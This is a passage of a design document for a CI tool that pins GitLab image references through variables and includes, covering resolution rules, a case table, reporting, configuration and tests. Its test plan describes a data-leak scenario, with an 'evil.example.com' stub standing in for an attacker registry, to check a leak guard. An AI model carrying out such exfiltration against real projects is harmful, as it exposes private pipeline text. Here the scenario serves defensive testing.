which reads `CI_SERVER_HOST` as it does for every GitLab call today; a local run on a
self-managed instance needs the host configured, as C3 and C4 already do (README). A clone
whose origin is a mirror on another host gets unknown project values (safe: those uses are
skipped).

| Name | Derived value | Needs |
|---|---|---|
| `CI_SERVER_HOST` | host | server |
| `CI_SERVER_PORT` | port, else `443` | server |
| `CI_SERVER_PROTOCOL` | `https` | server |
| `CI_SERVER_URL` | `https://host` + `:port` if ≠ 443 | server |
| `CI_SERVER_FQDN` | `host` + `:port` if ≠ 443 (research §7 fact 9; no relative root offline, D48) | server |
| `CI_API_V4_URL` | `CI_SERVER_URL/api/v4` | server |
| `CI_DEPENDENCY_PROXY_SERVER` | `host:port` (port always, 443 default) | server |
| `CI_TEMPLATE_REGISTRY_HOST` | `registry.gitlab.com` | — |
| `CI_PROJECT_PATH` | `path` | project |
| `CI_PROJECT_NAME` | last segment | project |
| `CI_PROJECT_NAMESPACE` | path without last segment | project |
| `CI_PROJECT_ROOT_NAMESPACE` | first segment | project |
| `CI_PROJECT_PATH_SLUG` | lowercase, non-`[0-9a-z]` → `-`, trimmed `-`, ≤ 63 bytes | project |
| `CI_PROJECT_URL` | `CI_SERVER_URL/path` | both |
| `CI_DEPENDENCY_PROXY_GROUP_IMAGE_PREFIX` | `host:port/<root ns lowercase>/dependency_proxy/containers` | both |
| `CI_DEPENDENCY_PROXY_DIRECT_GROUP_IMAGE_PREFIX` | `host:port/<namespace lowercase>/dependency_proxy/containers` | both |
| `CI_REGISTRY` | `registry.gitlab.com` iff host is `gitlab.com`; self-managed: unknown, in CI too (VD21) | server |
| `CI_REGISTRY_IMAGE` | `CI_REGISTRY/<path lowercase>` | both |
| `CI_DEFAULT_BRANCH` | unknown, in CI too (a project setting; not `origin/HEAD`, VD21) | — |

No process env name is read by the project pass (rev. 2): `GITLAB_CI`, `CI_PROJECT_DIR`, the
names in the table, and every secret (`CI_JOB_TOKEN`, `CI_REGISTRY_PASSWORD`, …) play no part
in the model. `CI_JOB_TOKEN` is still used for GitLab calls under D37, as today. (rev. 3) The
policy design reads `CI_REGISTRY_IMAGE` for one purpose only, the derived trusted registry
path in CI (P §11.2, PD36); it never becomes the value of `$CI_REGISTRY_IMAGE` here.

Any other predefined name (`CI_COMMIT_*`, `CI_PIPELINE_*`, `CI_JOB_*`, `CI_MERGE_REQUEST_*`,
`CI_ENVIRONMENT_*`, …), or a `CI_`/`GITLAB_` name not in the table → `$X is set at run time`.
A name in the table that is not known here → `$X cannot be computed here (<why>)`, where
`<why>` ∈ {`no origin remote`, `origin is not on <host>`, `GitLab host not configured`,
`self-managed registry host`, `a project setting`}.

### 6.6 Include entries (*owner*; research §3; propagation)

- Every string of an include entry (`local`, `project`, `ref`, `file`, `component`,
  `remote`, `template`) is expanded with the **computed predefined values only**. CI-file
  variables never apply. `inputs:` and `rules:` are not expanded.
- `$X` defined in `variables:` → `$X in include: (CI-file variables do not apply here;
  GitLab reads it as empty)`. `$X` undefined and not predefined → `$X in include: (a settings
  or trigger variable)`. Both are skipped.
- `component: <host>/<path>/<name>@<version>`: the host may be computed (`$CI_SERVER_FQDN`,
  `$CI_SERVER_HOST`). The version must be literal at the use site. Policy is today's C3
  (`resolve_component`: host gate, catalog-managed skip, SHA → `ok`). The new text keeps the
  written prefix: the version range is replaced by the SHA, and the comment is the old version
  (VD26). G1 builds C3b with literal hosts only (*owner*, Q6); the computed host is this
  step's. `$CI_SERVER_FQDN` and `$CI_SERVER_HOST` take the server value of §6.5 (VD23), not
  "the configured GitLab host" as the spec's C3b row says; that row is amended (§16).
  `CI_SERVER_FQDN` has no relative URL root here (D48), so on an instance with one, the
  composed reference names the wrong path and resolving it fails (coverage gap, §10).
- `{project, ref}` (C4): `project` may be computed. `ref` must be literal. The composed text
  is `{project}@{ref}` over two scalars (§5.5), and the edit lands in `ref`.
- Include entries inside followed files (rev. 2): nested local, project and component includes
  inherit the consumer's context (research §3), which is the same computed set here.
  (`remote`/`template` are not followed in this version, VD51.)

### 6.7 Occurrences

Every string scalar of the merged model, in every job and at top level, is scanned for
`$NAME`/`${NAME}`/`%NAME%`. The scan includes keys under `variables:`, `script`, `rules`,
`trigger`, `inputs` of include entries (unless an `image-paths` entry declares them targets),
`services[].variables` and `environment`. Each occurrence is bound through the scope it sits
in (job, global or include) and expanded transitively through definition values. Every
definition reached gets an `Occurrence`. Target uses are not occurrences. A child-pipeline
trigger job, and (rev. 3) a downstream trigger job whose pipeline is not read, gets one
occurrence per forwarded variable (§6.3); a followed downstream pipeline contributes its own
reads instead (VD52). The merged model includes followed files
(rev. 2), so a component's `script: echo $TAG` is an occurrence of the consumer's `TAG`. A
definition whose value reads `$D` is an occurrence of D or part of the same reference by
VD36 (§5.6 rule 2).

### 6.8 Case table

R = resolved (pinned/ok/updated as decided); S = skipped (reason); E = `unresolved` error row.

| # | Case | Example | Result |
|---|---|---|---|
| 1 | top-level definition, job use | `GO_IMAGE` + `image: $GO_IMAGE` (Ex6) | R at definition |
| 2 | already pinned in a variable | `E2E_IMAGE: …@sha256:<d>` (Ex5) | R `ok` (or re-pin when the digest moved) |
| 3 | job variable shadows top-level | `TAG` global and in job `b` | R: job `b` → its own `TAG`; other jobs → global |
| 4 | definition in a local include, use in root (or the reverse) | `.gitlab/ci/vars.yml` | R at the include's definition (if in run, §7) |
| 5 | same name in two includes / include and root | `X` in `a.yml` and `.gitlab-ci.yml` | R at the winning definition only (root last, later include wins) |
| 6 | `extends` chain | `.base: variables: {IMG: …}`, `job: extends: .base` | R at `.base`'s definition |
| 7 | `variables: null` in extending job | — | base variables dropped → S (undefined) or R via global |
| 8 | `!reference [.vars, variables, IMG]` | — | R at `.vars`'s `IMG` scalar |
| 9 | anchor/alias/merge key | `.defaults: &d {variables: {IMG: …}}`, `<<: *d` | R at the anchor's scalar |
| 10 | `default: image: $IMG` | — | per job that inherits it; R |
| 11 | chain | `IMG: "$REG/app:$TAG"` | R at `TAG` (tail) |
| 12 | chain ends in use-site literal | `image: $REG/app:1.2` | R at use site |
| 13 | tail is computed | `image: $CI_REGISTRY_IMAGE` (tagless) | S `the reference ends in $CI_REGISTRY_IMAGE (computed; nothing to edit)` |
| 14 | run-time predefined | `…:$APP_VERSION-$CI_COMMIT_TAG` (Ex1 shape) | S `$CI_COMMIT_TAG is set at run time` |
| 15 | undefined (settings/group/instance/dotenv) | `$DEV_MODEL_VERSION_IMAGE` (Ex4) | S `$X is not defined in the CI files (a settings, group, instance or run-time variable)` |
| 16 | one variable, two artifacts | `TAG` in `app:$TAG`, `worker:$TAG` | E at `TAG` |
| 17 | variable also read elsewhere | `APP_VERSION` in image + push tag (Ex1) | S `$APP_VERSION is also used at f:l (…)` |
| 18 | variable also used as a disabled kind / ignored ref | — | S (also used …) |
| 19 | same artifact, many uses | `$GO_IMAGE` in 5 jobs | R once, 5 `uses` |
| 20 | cycle | `A: $B`, `B: $A` | S `variable cycle: $A -> $B -> $A` |
| 21 | `expand: false`, value has `$` | `{value: "x$Y", expand: false}` | S `$X has expand: false and contains $` |
| 22 | `expand: false`, value literal | — | R (hash-form `value:` scalar is the site) |
| 23 | hash form with `options:` | `PROMOTE_TO` (Ex3) | S `$X has options: (the value must stay one of them)` (frozen) |
| 24 | `parallel:matrix` variable | `matrix: [{GO: ["1.25","1.26"]}]` | S `$GO comes from parallel:matrix` for every use that reads it (job names and `needs:parallel:matrix` repeat the values) |
| 25 | `rules:variables` / `workflow:rules:variables` | `PUSH_ARGS` under `rules:` (Ex6) | S `$X is set by rules:variables (f:l)` |
| 26 | `inherit:variables: false` / list | — | globals filtered; R/S accordingly |
| 27 | job `variables: {}` | — | S `job <j> has variables: {} (GitLab's docs and source disagree)` (VD27) |
| 28 | unknown `extends` / cycle / > 11 | — | S `extends: …` |
| 29 | unknown `!reference` | — | S `!reference: <path> not found` |
| 30 | `${X:-y}`, `${X#…}` | — | S `unsupported expansion ${X:-y}` |
| 31 | `$$` | — | S `$$ escape (not modelled)` |
| 32 | `$[[ inputs.x ]]` | this repo's `.gitlab-ci.yml` | S `$[[ … ]] interpolation (step 2)` |
| 33 | typed plain scalar | `GO_VERSION: 1.20` (GitLab reads `1.2`) | S `unquoted 1.20 is read by GitLab as 1.2 (quote it)` for every use that reads it (VD28) |
| 34 | block / multi-line definition | `IMG: >-` | S `$X is defined by a block or multi-line scalar` (frozen) |
| 35 | null / list / map value | `IMG:` | S `$X has no string value` (every use that reads it) |
| 35b | one use site, several jobs, different artifacts at a use-site edit site | `.tpl: image: …/app:$TAG-alpine` | E at the use site (rule 4) |
| 36 | definition scalar has escapes | `"a\u0041"` | S `edit site has escapes` |
| 37 | include component, computed host | S8 | R at use site, variable text kept |
| 38 | include component `@$VAR` (YAML-defined) | S9 | S `$VAR in include: (CI-file variables do not apply here; GitLab reads it as empty)` |
| 39 | include `{project: $CI_PROJECT_NAMESPACE/x, ref: v1}` | — | R at `ref` |
| 40 | include path with a variable | `local: $CI_PROJECT_NAME.yml` | followed if computed; else unfollowable (S for the pipeline's variable uses) |
| 41 | unfollowable local include | missing file | S `include <f> cannot be followed (…)` (all variable uses of the pipeline) |
| 42 | conditional local include | `rules:` on entry | its definitions frozen (S) |
| 43 | external include defines or reads the same name | component with `variables: X`, or `script: … $X` | followed (rev. 2): its definitions merge in GitLab's order, its readers block (rule 2); its definitions are never edit sites (45b) |
| 43b | external include cannot be read | 404, no credentials, unknown host, `~latest` | S `include <label> could not be read (<msg>)` for every variable use of the pipeline; one warning |
| 43c | `follow = false` | any external include | S `include <label> is not followed (follow = false)` for every variable use of the pipeline; a `verbose` note |
| 44 | trigger forwards top-level variable to child | `trigger: include: local: child.yml` | parent definition: S (also used … forwarded); child use: S `forwarded from the parent pipeline` |
| 45 | definition in a context file | §7 | S `$X is defined in <f>, which is not in this run's files` (after rule 1, VD38) |
| 45b | definition in a followed file | `image: …/app:$TAG`, `TAG` defined in a component | S `$X is defined in <label>, an external include (read only)` at the use site |
| 46 | use in an orphan file, defined there | component template with own `variables:` | R in file scope; consumers in other projects are not searched (§7) |
| 47 | use in an orphan file, undefined | — | S `$X is not defined in <f> or its includes (no file in this repository includes <f>)` |
| 48 | `image-paths` under `include.*.inputs.*` with `$X` | — | composed in global scope; R/S as above |
| 49 | `image-paths` on a definition scalar | `variables.TOOLS_IMAGE` | explicit use; rule 2 waived (VD11) |
| 50 | tag spans parts under `--update` | `app:$V-alpine` | pinned, not updated (VD13) |
| 51 | a pushed reference | `PUSH_ARGS: "--destination …"`, `target_repo` input | never a target; any variable it reads is blocked by rule 2 |
| 52 | definition reading `$D`, read only by target uses | `IMG: "$REG/app:$TAG"`, `image: $IMG` | R at `TAG` (`variable-part`; VD36) |
| 53 | definition reading `$D`, read by a non-target | `PUSH_ARGS: "--destination …:$TAG"`, `script: … $PUSH_ARGS` | S at `TAG`: `$TAG is also used at f:l ($PUSH_ARGS)` |
| 54 | definition reading `$D`, read by nothing in the files | `TC_IMAGE: "…/app:$TAG"` (testcontainers) | S at `TAG`: `… ($TC_IMAGE, read only through the environment)` |
| 55 | a use that cannot be composed reads `$D` | `…:$V-$CI_COMMIT_TAG` beside `…:$V` | S at `V`: `…, which cannot be resolved (…)` (VD37) |
| 56 | category rule `off` for a use | `where = variable-part` → `off` | the use is a reader (VD35); its definitions S, text per the policy design |
| 57 | conflict and context/frozen at once | `TAG` in a context file, two artifacts | E (VD38) |
| 58 | (rev. 3) downstream pull of the same artifact | S36 | R at the parent's definition; the downstream site in `uses` (VD52, VD53) |
| 59 | downstream non-pull read | S37 | S `$X is also used at <label>:l (script)` |
| 60 | downstream not readable / not followed | S38 | S `… (forwarded to downstream X, which could not be read)` / `… (forwarded to downstream X (follow = false))` |
| 61 | every use holds followed text, destination not trusted | S28 | S `text from <label> would be sent to <host>, which is not a trusted registry (leak guard)` (VD47) |
| 62 | same, destination trusted, or `send-followed-text` on | S29, S30 | R; with the opt-in, one `trust` warning per run |
| 63 | `remote:` / `template:` include | S40 | S `include <label> is not followed in this version` for every variable use of the pipeline (VD51) |
| 64 | include-entry use in a pipeline with an unreadable include | S34 | R as without the include (VD5, rev. 3) |
| 65 | group with an `off` use and other uses | S35 | S `$X is also used at f:l (pinning off by <rule>)` (VD35) |
| 66 | group whose uses are all `off` | S16, S17 | S `pinning off by <rule>` at the edit site (VD35) |

---

## 7. File-set questions

| Question | Answer |
|---|---|
| A file a pipeline includes is **outside the walked set** (globs, explicit paths, a run from a subdirectory, D60-style `files`) | It is read as a **context file** (`ProjectFile.in_run = false`): its definitions, jobs and uses count, but it is never written and none of its per-file targets is reported. A group whose edit site is in a context file → `skipped ($X is defined in <f>, which is not in this run's files)` at the first use site in the run (VD2: respects the user's file selection; D60 keeps `ci/.gitlab-ci.yml` unpinned on purpose). |
| `.gitlab-ci.yml` is not walked (run from a subdirectory, D62) | Read as context to learn the scopes (VD3). |
| A file is **walked but no file includes it** (component templates, a CI library included by other projects, samples) | It is an orphan root (§6.1): its own top-level and job variables plus its includes (VD4). Reasons say so. Its definitions stay pinnable (rev. 2; *owner* did not object): readers this project can see block as anywhere; a consumer that sets the same variable wins over the template's value (component and include variables merge under the consumer's, propagation), and a wrong digest fails the pull loudly; a consumer that reads a partial value through its environment is R9. Consumers are not searched, not even among the run's other repositories: variables never cross projects (P §5). |
| A file is included by several roots (main and a child, or two orphans) | Its uses are evaluated per root. Groups are formed across all roots. Different artifacts through one definition → rule 1. |
| A `.gitignore`d file is included | Read as context like any other repository file. Include globs honour `.gitignore` (VD29). |
| An include path leaves the git root | Refused: unfollowable. |
| An **external include** (`project`, `component`; rev. 3: not `remote`, `template`, VD51) | Followed (rev. 2, §6.1): read as a context file with a label (VD42), never written, never given rows; its sites appear in `uses` and reasons. A group whose edit site is in it is skipped at the use site (row 45b). Unreadable or not followed: warning or note, and the pipeline's variable uses are skipped (VD5). |
| A run covers **several git repositories** (a group folder, or explicit files from several repositories) | One pass per repository (P §5; §5.4): own `ProjectEnv`, roots and variable scope. One repository of the run can be another's followed source (VD39). Every pass sees the text read once at the start of the run (VD43), so pass order does not change results. |
| A local source is a checkout on another commit than the include's ref | (rev. 3) The include's ref is read from the checkout's git objects (VD40, VD50); the working tree and its uncommitted changes play no part (VD57). A ref the checkout does not have → the next source (the API). The `verbose` note names the directory, the matched ref and the commit (§12 R1). |
| A downstream project (`trigger: project`) | (rev. 3) Its root file is followed as context (§6.3, VD52); never written. |
| A use site in a context file whose definition is in a run file | The definition is pinned. The use counts in `uses` and in the sharing rules (VD2). |

---

## 8. Report and JSON

Rows keep their meaning: `file:line` is where `old` is written and where `new` would be
written. Changes:

- **Group row**: `file:line` = the edit site. `kind` = kind of the first use. `reference` =
  the **composed** text (`registry.example.com/teamc-docker-virtual/golang:1.26`).
  `old`/`new` = the edit-site token as today.
- **New optional row keys** (JSON, after `reason`):
  - `variable`: the name whose definition is at `file:line` (definition edit sites only);
  - `uses`: `[{"file": "<display>", "line": <1-based>}, …]`, the use sites, sorted, deduped.
    Present when ≥ 1 use site differs from `file:line`. A use in a followed file has its label
    as `file` (VD42) and (rev. 3, L4, VD56) `"external": true`, so a consumer can tell a label
    from a path;
  - (rev. 3, VD56) `reason_class` on every `skipped` and `unresolved` row: one of the closed
    set of P §10.6 (`off`, `shared`, `outside`, `unknown-value`, `frozen`, `follow`, `trust`,
    `policy`, `error`). The end-of-run summary (P §10.6) groups by it.
- **Use-site rows** (edit at a use-site literal, or skipped at the use site): `reference` =
  the composed text when composition succeeded, else the value as written. No `variable`.
  The reason names the variable.
- **Human line**: today's line plus, when `variable` is present,
  `  ($NAME used at {file}:{line}[, {file}:{line}][, … +{n} more])`, at most 3 sites (VD30).
  Example:
  `.gitlab-ci.yml:12  gitlab-ci:image  pinned  registry.example.com/teamc-docker-virtual/golang:1.26 -> registry.example.com/teamc-docker-virtual/golang:1.26@sha256:…  # registry.example.com/teamc-docker-virtual/golang:1.26  ($GO_IMAGE used at .gitlab/ci/build.yml:4, .gitlab-ci.yml:30)`.
  All values are `escape`d as today.
- **Schema**: `schema_version` stays `1` (VD20). The new keys are optional and additive,
  `status` has no new value, and `file`/`line`/`old`/`new` keep their meaning. Visible
  changes: rows for `$VAR` references move from use sites to definitions, several uses fold
  into one row, and `reason` texts change. They appear as reviewed snapshot diffs (spec §11).
  Q2 closed (*owner*): v1 is kept. The README states the rule: additive optional keys keep the
  version.
- **Warnings and notes** (rev. 2): an include or downstream pipeline that cannot be read is a
  warning (class `follow`); so is a `remote:`/`template:` include (VD51). A bad `sources`
  entry is a `follow` warning, a foreign-owned checkout and the `send-followed-text` notice
  are `trust` warnings (VD47, VD49). The source of each followed file is a `verbose` note;
  each fetch is a `debug` line. Dedup key for followed files: (label, message), no line
  (rev. 3, L3). Channel, levels, the end-of-run summary and JSON shape follow P §10. They are
  not rows and do not change exit codes.
- **Ignore patterns** (D41) match the composed reference **or** the use site's value as
  written (VD10).
- **Exit codes**: unchanged. A conflict is `unresolved`, so exit 1. A context or followed file that
  fails to read or parse is not a file error, because it is not in the run: its pipeline's variable
  uses are skipped (§6.1). A run file that fails is a file error, exit 2, as today.

---

## 9. Configuration and CLI

Every default below lives in the policy design's central defaults table (P §7, §9.5; *owner*,
round 2b), the single source for the code, `config show` and the README. This section states
values only.

- **Categories** (rev. 2, *owner*; replaces rev. 1's `[plugins.gitlab-ci] variables` key).
  Whether a pin may be written into a definition is a rule of the policy design's table
  (P §8.2), dimension `where`: `variable` and `variable-part` (§5.5), both **on**
  by default; `literal` covers edits at the use site. This design supplies each group's class
  (VD33) and treats a use whose matched rule is `off` as a reader (VD35). (rev. 3, *owner*
  Q3) When both variable classes are off, the project pass still runs: groups of class
  `variable`/`variable-part` get `skipped (pinning off by <rule>)` at the definition, and
  use-site literals such as `image: $REG/app:1.2` are still pinned (S16, VD34). Following
  still runs, because composition needs the included definitions; `--no-follow` stops it.
- **Opt-out shorthands** (*owner*, Q4): `PIN_TOOLKIT_VARIABLES=false` (boolean, parsed like
  `PIN_TOOLKIT_GITIGNORE`, D63) and `--no-variables` (presence only) set both variable classes
  `off` at the env and CLI layers. They are not a second switch: `config show` lists the
  resulting category rules with their origin. The name also covers plugins that get a project
  pass later (helm values, Actions `env:`).
- `[plugins.gitlab-ci] follow = true | false` (default on, *owner*), env
  `PIN_TOOLKIT_FOLLOW`, flag `--no-follow` (rev. 3, M5: P §9.6, PD24): follow external includes
  (§6.1) and downstream pipelines (§6.3). `false`: no fetch, and variable uses in pipelines
  with external includes are skipped (VD41); a trigger job forwarding into a downstream
  pipeline is a reader (VD52).
- `[plugins.gitlab-ci.sources]` (*owner*; rev. 3): `"group/project" = "<local path>" |
  "<url>"`. A **local path** is allowed only in the global config and in a trusted group
  config (VD48; P §11); in a repository config it is a config error of that project (S27).
  It is relative to the directory of the config file that sets it and must name a git
  checkout whose origin path is that project; it is read at the include's ref (VD40). A
  **URL** `https://host[:port]/<path>` is allowed in every file layer and names the project on
  a GitLab host, fetched through the API under the existing credential rules (D31, D37,
  D45); a host outside the resolve set (D40) makes the includes of that project unreadable
  with a `follow` warning (rev. 3, L8, VD44). Entries merge per key across layers (the nearer
  layer wins) and win over the automatic mapping (VD39).
- **Layers** (rev. 2 fixes "any layer"; rev. 3): `follow` is valid in the repository file and
  in a trusted group config, not in the global file. `[plugins.gitlab-ci.sources]` is valid in
  all three; rev. 3 adds it, and only it, to the global file's schema
  (`config/global.rs`, `GlobalFile`), so that a user can map local checkouts without a group
  folder.
- **Trust keys** (rev. 3, P §11): `trusted-registries` (the safe destinations of VD47, and
  `own`), `send-followed-text` (the opt-in of VD47; env `PIN_TOOLKIT_SEND_FOLLOWED_TEXT`, flag
  `--send-followed-text`), `trusted-groups`. Their layers and defaults are P §11.6 and P §7; a
  repository config cannot set any of them.
- Nothing else is new. Predefined server values follow the existing host chain (D40,
  `--gitlab-host`, `PIN_TOOLKIT_GITLAB_HOST`, `GITLAB_URI`, `CI_SERVER_HOST`). There is no key
  for a self-managed `CI_REGISTRY` or a relative URL root (Q3 closed, *owner*: wait for a
  request; then a registry-host mapping next to `gitlab-hosts`), and none for a custom CI
  config path (Q5 closed).

---

## 10. Test strategy

Typechecker first: the new types make "an edit in another file" and "a part without a site"
impossible to express wrongly (`Composed::splice` is the only way from text to bytes).

| Layer | Covers | Needs |
|---|---|---|
| Unit, `pin_core::origin` | `text`, `defs`, `tail`, `splice` (insertion at the end, range inside one leaf, refusal across leaves, non-verbatim refusal); class (VD33); share rules 1–6 as pure functions over hand-built `Project`s, including VD35–VD38 | nothing |
| Unit, `pin_core::yaml::tree` | collection anchors, merge keys, `!reference` args, spans equal `scan`'s for every scalar (property over all existing fixtures) | fixtures |
| Unit, `pin_core::git::origin` | https/ssh/scp-like, port, userinfo dropped (asserted absent from every field), `.git` suffix, worktree `gitdir:` + `commondir` | temp dirs |
| Unit, `pin_core::git::read_at` (rev. 3) | ref order of VD50 (a tag and a branch of the same name → the tag; `refs/remotes/origin/R` before `refs/heads/R`; a 40-hex SHA; no ref → `origin/HEAD`); the working tree is ignored (an uncommitted edit is not seen); a symlink or submodule tree entry refused; reftable, SHA-256 and missing-object repositories → *unusable*; owner predicate (pure over uid pairs) | repositories built in temp dirs with `gix` in the test (no `git` binary needed); a packed-refs case; reftable and SHA-256 are detected from `.git/config` (`extensions.refStorage`, `extensions.objectFormat`), so a config file is the fixture |
| Unit, leak guard (`pin_core::run`, rev. 3) | VD47 over hand-built `Project`s: representative = first use without followed text; all uses followed → trusted / opt-in / skipped; `location() = None` → skipped; the guard runs after every other skip (VD38) | nothing |
| Unit, `pin_gitlab_ci::vars` | §6.5 table (derived values and every unknown case; no env input); expansion tokenizer per sink; Psych typing table (VD28) | none; the Psych table is checked once against Ruby by the builder (`nix shell nixpkgs#ruby`) and frozen as a test table |
| Unit, `pin_gitlab_ci::pipeline` | each row of §6.8, as a fixture directory → expected per-use outcome (`Ok(text, tail site)` or `Err(reason)`) and expected occurrences; roots (in-degree 0, a cycle → lowest path); `externals` wants for `project` (file list, no ref), `component` (both template paths), a local include inside a followed project file, and (rev. 3) a downstream `trigger: project` (branch, default branch, `forward: {yaml_variables: false}` → no want, `$` in `project:` → unreadable); no wants for a pipeline without a `$` target use (VD55); `remote`/`template` → the not-followed reason (VD51); the forwarded scope of a downstream pipeline (rows 58–60); the node budget (VD54) | `tests/fixtures/vars/<case>/` (multi-file; followed files served from memory) |
| Unit, follow phase (`pin_core::run`) | source order (VD39 rev. 3: `sources` > run repository > `group_dirs` checkout > API); a local source qualifies only with a matching origin and owner (VD48, VD49); a `sources` local path from the repository layer never reaches the phase (config error); one request per external file (memo); 150 limit (VD45); one warning per (label, message); the D45 and job-token hints; `follow = false` fetches nothing | temp dirs; wiremock GitLab (Files API) |
| E2E (pin-toolkit, wiremock registry + GitLab) | S1–S43: human + JSON + every edited file, as insta snapshots; exit codes; the end-of-run summary (stderr) | fixtures from the owner's examples, anonymised: `ex6-go-image`, `ex5-pinned`, `ex1-shared-version`, `ex4-dotenv`, `tools-image-include`, `conflict-tag`, `chain`, `component-fqdn`, `include-yaml-var`, `context-def`, `orphan-template`, `child-pipeline`; rev. 2: `variable-part-off` (S17), `push-args` (S18), `env-only-chain` (S19), `failed-composition` (S20), `group-follow` (two repositories, S21), `follow-api` (S22), `follow-unreadable` (S23), `follow-off` (S24), `conflict-context` (S25), `ci-twin` (S26); rev. 3: `classes-off` (S16), `exfil-sources` (S27), `exfil-guard` (S28; a second wiremock server stands for `evil.example.com` through the existing registry base-URL override), `trusted-registry` (S29), `send-followed-text` (S30), `local-at-ref` (S31), `sources-wrong-origin` (S32), `group-dirs-sibling` (S33), `include-entry-exempt` (S34), `mixed-off` (S35), `downstream-pull` (S36), `downstream-push` (S37), `downstream-unreadable` (S38), `no-dollar-no-fetch` (S39), `template-include` (S40), `foreign-owner` (S41), `reftable-sibling` (S42), `follow-budget` (S43) |
| Properties | ∀ fixture: bytes outside ⋃ edits identical, **per file, across the project**; idempotent: second run has 0 edits; ∀ group: after its edits, every use composes to the planned text and every other use is unchanged (the post-check, asserted independently of the code path); VG4: ∀ existing fixture: output equals the frozen baseline (§15.1) snapshot. Rev. 2: ∀ fixture without a group folder and without a self-managed host: output with the CI job env set (`CI=true` included) equals output without it (VD22; rev. 3: the group layer and the CI-derived own registry path are the two stated exceptions, P §6.1, §11.2); ∀ followed file and ∀ checkout read as a source: bytes unchanged after the run, **working tree included** (rev. 3); ∀ group-folder fixture: output is the same for every order of its repositories (VD43). Rev. 3: ∀ fixture ∀ request in the wiremock logs: if the request carries followed text, its host is trusted or the opt-in is on (VG6); P5 over `group-follow` and `group-dirs-sibling`: rows of `app` from the group folder = rows from inside `app` (M1) | existing harness |
| Oracle (live, **opt-in, not gating**, rev. 2 *orchestrator*: run by hand per release candidate; `PIN_CI_LIVE=1` + `PIN_CI_LIVE_GITLAB_PROJECT` (new) naming a scratch project, API token from env; results go to the release notes) | for each fixture directory pushed to a branch of a scratch project: `GET /projects/:id/ci/lint?content_ref=<branch>&dry_run=true&include_jobs=true&include_merged_yaml=true` → `merged_yaml` job keys `image`/`services`/`variables` must equal the model's merged view as written; per job, the dry-run job variables (if the response carries them; else record the gap) must equal the model's effective map for the names the model reads; settles `variables: {}` (VD27) | scratch project + token (human prerequisite) |
| Runner expansion | `image:` expansion by the Runner (`$$`, undefined → empty) | **coverage gap**: one manual pipeline per release candidate on the owner's GitLab with jobs that `echo` the image they run (propagation's method) |

Planted violations (each check is seen red once; tick when observed):

- [ ] swap the include merge order (root not last) → pipeline unit for case 5 fails, oracle fails
- [ ] make top-level win over job → case 3 fails
- [ ] drop the occurrence rule → `ex1-shared-version` snapshot shows a write into `APP_VERSION`
- [ ] let `include:` entries see CI-file variables → `include-yaml-var` resolves instead of skipping
- [ ] write into a context file → `context-def` property (context file bytes unchanged) fails
- [ ] skip the post-check → a hand-built `Project` whose plan changes a second use makes the post-check test fail
- [ ] flip one byte outside a definition's span → byte-exact property fails
- [ ] stop stripping userinfo → `git::origin` test (no `@` in host/path) fails
- [ ] stop dropping claimed per-file targets → duplicate-row invariant test fails
- [ ] (rev. 3) skip the pass when both variable classes are off → S16 snapshot loses the `$REG/app:1.2` pin
- [ ] treat a definition that nothing reads as part of the reference → `env-only-chain` writes `TAG`
- [ ] treat every definition that reads `$D` as part of the reference → `push-args` writes `TAG`
- [ ] drop `Failed.defs` → `failed-composition` writes `V`
- [ ] check skips before rule 1 → `conflict-context` shows `skipped` instead of `unresolved`
- [ ] treat an unreadable external include as reading nothing → `follow-unreadable` pins a variable
- [ ] write into a followed file → the source-bytes property fails on `group-follow`
- [ ] read `CI_REGISTRY` from the job env → the CI-env property fails on `ci-twin`
- [ ] let the API win over the run's repository → `group-follow`'s wiremock log shows a request (expected none)
- [ ] flip the `variable-part` default → S3 snapshot fails
- [ ] (rev. 3, H1 c) drop the leak guard → `exfil-guard`: the `evil.example.com` stub receives a request (expected none), and the VG6 property fails
- [ ] (H1 a) accept a local `sources` path from the repository layer → `exfil-sources` loads instead of the config error
- [ ] (H1 b) skip the origin check of a local source → `sources-wrong-origin` reads the directory (no API request, no warning)
- [ ] (H2) read the working tree instead of the ref → `local-at-ref` misses the `script` reader and pins `TAG`
- [ ] count a repository-layer `trusted-registries` entry as safe → P's `repo_cannot_trust` test loads the config
- [ ] (owner round 4) treat a downstream pull of the same artifact as a reader → `downstream-pull` shows `skipped`
- [ ] treat a downstream `script:` read as harmless → `downstream-push` writes `APP_VERSION`
- [ ] (M2) apply VD5 to include-entry uses → `include-entry-exempt` skips the component
- [ ] (M4) drop `off` uses from a group instead of counting them → `mixed-off` writes `TAG`
- [ ] (L10) fetch for every pipeline → `no-dollar-no-fetch` wiremock log shows a request
- [ ] (M1) look for siblings only among the run's repositories → `group-dirs-sibling` asks the API
- [ ] accept a foreign-owned checkout outside `trusted-groups` → `foreign-owner` reads it
- [ ] drop the node budget → `follow-budget` test runs past its time limit or reads the file

Coverage gap (human, per release): Runner-side expansion (above); a self-managed instance with
a relative URL root (derived values lack the root, D48; §6.6); settings variables that
override a pinned definition (unobservable by design; documented in the README); a real
`CI_JOB_TOKEN` fetch of another project's file (job-token allowlist; one manual job on the
owner's GitLab); readers that use only the environment (R9; unobservable by design). Rev. 3:
a real foreign-owned checkout (needs a second user; the predicate is tested); real reftable
and partial-clone repositories made by `git` (by hand once per `gix` upgrade); a downstream
project with a custom CI config path (not detectable); `nix build .#pin-toolkit-static` with
`gix` (musl static linking is untested by the evaluation; acceptance step of V1e).

---

## 11. Later steps and how the model takes them

- **Step 2, `$[[ inputs.x ]]`.** Interpolation is text substitution before merge (research
  §4). An input becomes a new definition kind: its value scalar is `spec:inputs:<x>:default`
  in the component file, or the consumer's `include: … inputs: <x>:`. `Part::Var` already
  carries any `DefId`. The plugin adds an "input" scope, evaluated per consumer, and the
  sharing rules apply unchanged. A default that consumers outside the repository may override
  is a frozen-or-caveat decision for step 2. `| expand_vars` maps to the include sink (§6.4).
  `$VAR` inside an input value composes further through job scope, which the recursive
  `Part` tree already allows. This repository's `release-image` job (S13) is the first
  fixture. Followed component files (rev. 2) give step 2 their `spec:inputs` defaults to read;
  a default in a followed file is read-only, so such an input is skipped like row 45b.
- **Step 3, composition recipes** (for example a mirror component's
  `{source_registry}/{source_image}:{source_tag}`, pinned into `source_digest`). A recipe use
  is a `Composed` over several sibling scalars plus `Computed` separators. C4's
  `{project}@{ref}` already proves the shape in step 1. The new piece is an edit that writes a
  **different** scalar from the tail: `Plan` gains `writes: Vec<(Site, String)>` (an absent
  key is inserted by a plugin-provided splice). The post-check and sharing rules cover it
  unchanged. Recipes are declared only for pull fields, never for `target_*`.
- **Helm (M8) and Actions (M9)** reuse `origin`: values `image.repository` + `image.tag`
